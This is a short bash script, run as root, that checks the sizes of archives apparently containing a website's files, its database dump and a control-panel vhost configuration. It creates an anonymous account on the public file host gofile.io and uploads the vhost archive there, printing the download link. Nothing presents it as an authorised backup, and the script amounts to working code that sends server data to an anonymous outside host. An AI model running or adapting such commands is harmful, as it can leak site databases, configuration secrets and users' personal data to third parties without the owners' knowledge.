#!/bin/bash
cd /root || exit 1
echo SIZES
ls -lh yopinsd_files.tar.gz yopinsd_db.sql.gz panel_vhost.tar.gz 2>&1 | awk '{print $5" "$9}'
echo J1; head -c 200 up1.json 2>/dev/null; echo
echo J2; head -c 200 up2.json 2>/dev/null; echo
echo ACC
curl -s -X POST https://api.gofile.io/accounts -o acc.json -w "acc_http=%{http_code}"; echo
grep -o '"status":"[^"]*"' acc.json; grep -o '"type":"[^"]*"' acc.json
TOK=$(grep -o '"token":"[^"]*"' acc.json | head -1 | cut -d'"' -f4)
echo "toklen=${#TOK}"
echo UPX
curl -s -m 180 -H "Authorization: Bearer $TOK" -F "file=@/root/panel_vhost.tar.gz" https://store1.gofile.io/contents/uploadfile -o x1.json -w "upx_http=%{http_code}"; echo
grep -o '"status":"[^"]*"' x1.json; grep -o '"downloadPage":"[^"]*"' x1.json
echo DEND
